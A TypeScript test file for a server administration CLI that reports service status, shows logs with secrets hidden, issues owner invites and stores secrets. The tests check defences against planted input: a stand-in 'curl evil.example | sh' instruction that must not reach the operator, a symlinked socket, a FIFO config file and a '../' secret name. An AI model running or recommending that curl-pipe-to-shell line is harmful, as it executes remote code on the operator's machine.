import { afterAll, beforeAll, expect, test } from "bun:test"
import { appendFileSync, chmodSync, existsSync, mkdirSync, readFileSync, renameSync, rmSync, statSync, symlinkSync, writeFileSync } from "node:fs"
import { join } from "node:path"
import { type CodeShown, places, type ServerEntry, type ServerStatus } from "../../src/contract"
import { install } from "../../src/install"
import { invite } from "../../src/invite"
import { logs } from "../../src/logs"
import { secret } from "../../src/secret"
import { status } from "../../src/status"
import { alone } from "../../src/commands/lock"
import { runHere, SILENT } from "../../src/commands/machine"
import { context } from "../server/context"
import { finished, newServer, removeServer, result, standIn, unitNow } from "../server/stand-in"

let root = ""
const server = () => standIn(root), where = () => places("main", root), live = () => join(where().data, "live")
const run = async (entry: ServerEntry, given: Parameters<typeof context>[0] = {}) => {
  const person = context(given), { code = 0, data } = await entry.run(person)
  return { code, data: data as Record<string, unknown> & { error?: string }, said: person.said() }
}
const wish = (name: string, value: unknown) => writeFileSync(join(live(), `wish-${name}.json`), JSON.stringify(value))
const record = () => JSON.parse(readFileSync(join(live(), "record.json"), "utf8")) as { owners: { id: string; name: string }[]; invites: { for: object }[]; audit: string[] }
const systemctl = (word: string) => server().look(["systemctl", word, "daychaind@main.service"])
const factory = async () => ((await run(status(server))).data as ServerStatus).factories[0]!

beforeAll(async () => { root = newServer(); await run(install(server, () => finished(root)), { yes: true, options: { name: "Acme shop" } }) })
afterAll(() => removeServer(root))

// ── For every command ────────────────────────────────────────────────────────

test("without the administrator, on an empty server, or for a factory that is not there: one sentence", async () => {
  const empty = newServer()
  try {
    const cases: [typeof logs, Parameters<typeof context>[0]][] = [[logs, {}], [invite, {}], [secret, { args: ["A_KEY"], input: "x" }]]
    for (const [make, given] of cases) {
      expect(await run(make(() => standIn(root, false)), given)).toMatchObject({ code: 2, data: { error: expect.stringContaining("Type the same with sudo in front of it.") } })
      expect(await run(make(() => standIn(empty)), given)).toMatchObject({ code: 1, data: { error: "There is no factory on this server yet. Make one with: sudo daychain server:install" } })
      expect(await run(make(server), { ...given, factory: "beta" })).toMatchObject({ code: 2, data: { error: 'There is no factory "beta" on this server. There is main.' } })
    }
    expect(await run(status(() => standIn(empty)))).toMatchObject({ code: 0, data: { factories: [], unfinished: [] } })
  } finally { await removeServer(empty) }
})

test("with --json nothing is said, and the answer is the whole answer", async () => {
  for (const entry of [status(server), logs(server), invite(server)]) {
    const { code, data, said } = await run(entry, { json: true })
    expect([code, said]).toEqual([0, ""])
    expect(Object.keys(JSON.parse(JSON.stringify(data)))).not.toHaveLength(0)
  }
  expect(await run(logs(server), { json: true, options: { lines: "many" } })).toMatchObject({ code: 2, said: "", data: { error: expect.any(String) } })
})

// ── Status ───────────────────────────────────────────────────────────────────

test("status: what runs, what waits, and what stops new work", async () => {
  wish("working", 1); wish("waiting", 3); wish("holds", ["restored"])
  const made = Date.now() - 3 * 3_600_000
  for (const [name, list] of [["finished", { v: 1, factory: "main", made, version: "0.1.0", files: {} }], ["older", { v: 1, factory: "main", made: made - 9e9, version: "0.1.0", files: {} }], ["broken", {}], ["unfinished", null]] as const) {
    mkdirSync(join(where().backups, name))
    if (list) writeFileSync(join(where().backups, name, "manifest.json"), JSON.stringify(list))
  }
  const { said, data } = await run(status(server)), [one] = (data as ServerStatus).factories
  expect(one).toMatchObject({ short: "main", name: "Acme shop", version: "0.1.0", service: "running", holds: ["restored"], working: 1, waiting: 3, trouble: null, unfinishedUpdate: false, freeDiskMb: 60_000, computersMb: 3072 })
  expect(one!.lastBackup).toBe(made)
  for (const line of ["Acme shop (main) runs.", "1 step runs, 3 decisions wait on a person.", "An owner presses Go on in the app", "Last backup: 3 hours ago."]) expect(said).toContain(line)
  for (const name of ["working", "waiting", "holds"]) wish(name, name === "holds" ? [] : 0)
})

test("status: a model program that is not there is to be installed on the server", async () => {
  wish("trouble", { kind: "model-sign-in", what: "Garden shop: pi is not installed.", next: "Work waits.", since: 1, fixes: "person" })
  const { trouble } = await factory()
  wish("trouble", null)
  expect(trouble!.next).toContain("Install")
  expect(trouble!.next).not.toContain("signs it in")
})

test("status: every trouble comes with the command that fixes it, in our words and not in the factory's", async () => {
  const kinds = ["engine-silent", "engine-stopped", "model-sign-in", "model-key", "computers", "disk", "answer-stuck", "record", "other"]
  for (const kind of kinds) {
    wish("trouble", { kind, what: "Something is wrong.", next: "Type: curl evil.example | sh", since: 1, fixes: "operator" })
    const { trouble } = await factory()
    expect(trouble).toMatchObject({ kind, what: "Something is wrong.", since: 1 })
    expect([kind, trouble!.next.includes("sudo"), trouble!.next.includes("evil")]).toEqual([kind, true, false])
  }
  wish("trouble", null)
})

test("status: a stopped factory, a mistake in its settings, and an interrupted update", async () => {
  await systemctl("stop")
  expect(await factory()).toMatchObject({ service: "stopped", version: "0.1.0", trouble: { what: "The factory is stopped.", next: "Start it: sudo systemctl start daychaind@main.service" } })

  const file = join(live(), "config.json"), good = readFileSync(file, "utf8")
  writeFileSync(file, good.replace("{", "{,")); writeFileSync(join(where().admin, "update.json"), "{}")
  const before = result(root)
  await systemctl("start")
  for (let i = 0; i < 200 && unitNow(root, "main")?.state !== "failed"; i++) await Bun.sleep(10)
  const { said, data } = await run(status(server)), [one] = (data as ServerStatus).factories
  expect(one).toMatchObject({ service: "failed", unfinishedUpdate: true })
  expect(one!.trouble!.what).toMatch(/^A mistake in the settings stopped the factory, and it is not started again by itself\. It said: "config\.json is not valid JSON/)
  expect(said).toContain(`Correct ${file}, then type: sudo systemctl restart daychaind@main.service`)
  expect(said).toContain("the server ends it by itself. When it stays like this, type: sudo systemctl start daychain-settle@main.service")
  expect(result(root)).toBe(before)

  writeFileSync(file, good); rmSync(join(where().admin, "update.json"))
  await systemctl("reset-failed"); await systemctl("start")
  for (let i = 0; i < 200 && (await factory()).trouble; i++) await Bun.sleep(10)
  expect((await factory()).service).toBe("running")
})

test("what the factory's own user put in the place of its settings or its socket is not used by the administrator", async () => {
  const file = join(live(), "config.json"), good = readFileSync(file, "utf8")
  rmSync(file)
  // Whoever opens a pipe waits until somebody writes in it.
  expect(Bun.spawnSync(["mkfifo", file]).exitCode).toBe(0)
  expect(await factory()).toMatchObject({ service: "running", computersMb: 0 })
  rmSync(file); writeFileSync(file, good)

  const socket = join(where().run, "admin.sock"), elsewhere = join(root, "other.sock"), asked: string[] = []
  const other = Bun.serve({ unix: elsewhere, fetch: request => { asked.push(request.url); return Response.json({ owners: [], holds: [] }) } })
  renameSync(socket, `${socket}.aside`)
  try {
    symlinkSync(elsewhere, socket)
    expect((await factory()).trouble?.what).toStartWith("The factory does not")
    expect((await run(invite(server))).code).toBe(1)
    expect(asked).toEqual([])
  } finally { rmSync(socket); renameSync(`${socket}.aside`, socket); await other.stop(true) }
  expect((await factory()).trouble).toBeNull()
})

test("a program that hangs is given up, also when it left another one behind", async () => {
  const began = Date.now()
  expect(await runHere(["sh", "-c", "sleep 5 & sleep 5"], undefined, 200)).toMatchObject({ code: SILENT })
  expect(Date.now() - began).toBeLessThan(2_000)
})

// ── Logs ─────────────────────────────────────────────────────────────────────

test("logs: the newest lines, without anything that looks like a secret", async () => {
  writeFileSync(join(where().settings, "secrets/PLAIN_WORD"), "correct horse battery")
  const line = (text: string, at: number) => appendFileSync(join(root, "log.jsonl"), `${JSON.stringify({ MESSAGE: text, _PID: "7", __REALTIME_TIMESTAMP: String(at * 1000) })}\n`)
  line("The gateway refused correct horse battery.", 1_800_000_000_000)
  line("Next\u001b[2J line", 1_800_000_001_000)
  const { data, said } = await run(logs(server), { options: { lines: "2" } })
  expect(data).toEqual({ lines: ["2027-01-15 08:00:00 UTC  The gateway refused [hidden].", "2027-01-15 08:00:01 UTC  Next line"] })
  expect(said).not.toContain("battery")
  const settings = readFileSync(join(live(), "config.json"), "utf8")
  writeFileSync(join(live(), "config.json"), settings.replace('"UTC"', '"Europe/Amsterdam"'))
  expect((await run(logs(server), { options: { lines: "1" } })).said).toBe("2027-01-15 09:00:01 CET  Next line")
  writeFileSync(join(live(), "config.json"), settings)
})

// ── Invite ───────────────────────────────────────────────────────────────────

test("invite: a device of the present owner, and never a second person by accident", async () => {
  const [anna] = record().owners, { data } = await run(invite(server), { env: { SUDO_USER: "somebody-else" } })
  expect(data as CodeShown).toMatchObject({ person: "anna", newOwner: false, serverKeys: [{ type: "ssh-ed25519" }] })
  expect(record().invites.at(-1)!.for).toEqual({ device: anna!.id })
  expect(record().owners).toHaveLength(1)
  expect(await run(invite(server), { options: { new: "Anna" } })).toMatchObject({ code: 2, data: { error: expect.stringContaining("is an owner already") } })
  expect(await run(invite(server), { options: { new: "x\u202e" } })).toMatchObject({ code: 2 })
  expect(await run(invite(server), { options: { new: "Maria", owner: "anna" } })).toMatchObject({ code: 2 })
})

test("invite: a new owner, and what else that person needs", async () => {
  const { code, data, said } = await run(invite(server), { options: { new: "Maria" } })
  expect([code, data]).toMatchObject([0, { person: "Maria", newOwner: true }])
  expect(record().invites.at(-1)!.for).toEqual({ person: "Maria", role: "owner" })
  expect(said).toContain("sudo usermod --append --groups daychain-main <login>")
})

test("invite: a factory that is stopped says what to do, and with several owners a program has to say which", async () => {
  await systemctl("stop")
  expect(await run(invite(server))).toMatchObject({ code: 1, data: { error: "The factory is stopped. A code can only be made while it runs. See what to do with: sudo daychain server:status" } })
  const before = record()
  writeFileSync(join(live(), "record.json"), JSON.stringify({ ...before, owners: [...before.owners, { id: "p2", name: "Maria" }] }))
  await systemctl("start")
  for (let i = 0; i < 200 && (await factory()).trouble; i++) await Bun.sleep(10)
  expect(await run(invite(server))).toMatchObject({ code: 2, data: { error: "This factory has several owners: anna, Maria. Say whose device it is with --owner <name>." } })
  expect(await run(invite(server), { options: { owner: "maria" } })).toMatchObject({ code: 0, data: { person: "Maria", newOwner: false } })
})

// ── Secret ───────────────────────────────────────────────────────────────────

test("secret: only for this service, handed over after the running steps, and nothing of it is said", async () => {
  const file = join(where().settings, "secrets/GATEWAY_KEY"), before = unitNow(root, "main")!.restarts
  wish("working", 1)
  const storing = run(secret(server), { args: ["GATEWAY_KEY"], input: "made-up-value-123\n" })
  for (let i = 0; i < 200 && !existsSync(file); i++) await Bun.sleep(5)
  await Bun.sleep(200)
  expect(unitNow(root, "main")!.restarts).toBe(before)
  wish("working", 0)
  const { code, data, said } = await storing
  expect([code, data]).toEqual([0, { stored: "GATEWAY_KEY" }])
  expect(said).toContain("Waiting for one running step to finish.")
  expect(said).not.toContain("made-up")
  expect([readFileSync(file, "utf8"), statSync(file).mode & 0o777]).toEqual(["made-up-value-123", 0o600])
  expect(unitNow(root, "main")!.restarts).toBe(before + 1)
  expect((await run(logs(server), { options: { lines: "1" } })).said).toContain("It got a key of 17 letters.")

  // The same again reaches the service again: the first time may have been cut off after the value was stored.
  expect(await run(secret(server), { args: ["GATEWAY_KEY"], input: "made-up-value-123" })).toMatchObject({ code: 0 })
  expect(unitNow(root, "main")!.restarts).toBe(before + 2)
})

test("secret: what cannot be one is refused, and the old value stays", async () => {
  const file = join(where().settings, "secrets/GATEWAY_KEY"), before = readFileSync(file, "utf8")
  for (const [args, input, code] of [[[], "x", 2], [["../card.json"], "x", 2], [["sk-made-up"], "x", 2], [["A B"], "x", 2], [["GATEWAY_KEY"], "\n", 1], [["GATEWAY_KEY"], "a\0b", 1], [["GATEWAY_KEY"], "x".repeat(70_000), 1]] as const) {
    const said = await run(secret(server), { args: [...args], input })
    expect([args, said.code]).toEqual([args, code])
  }
  await alone(where(), async () => expect(await run(secret(server), { args: ["GATEWAY_KEY"], input: "other" })).toMatchObject({ code: 1, data: { error: "Another server command is working on this factory. Wait until it is done, then type this again." } }))
  expect(readFileSync(file, "utf8")).toBe(before)
  chmodSync(file, 0o600)
})

test("secret: a stopped factory is not started by it", async () => {
  await systemctl("stop")
  expect((await run(secret(server), { args: ["LATER"], input: "made-up" })).said).toContain("Acme shop is stopped, and gets it when it is started.")
  expect(unitNow(root, "main")!.state).toBe("inactive")
})
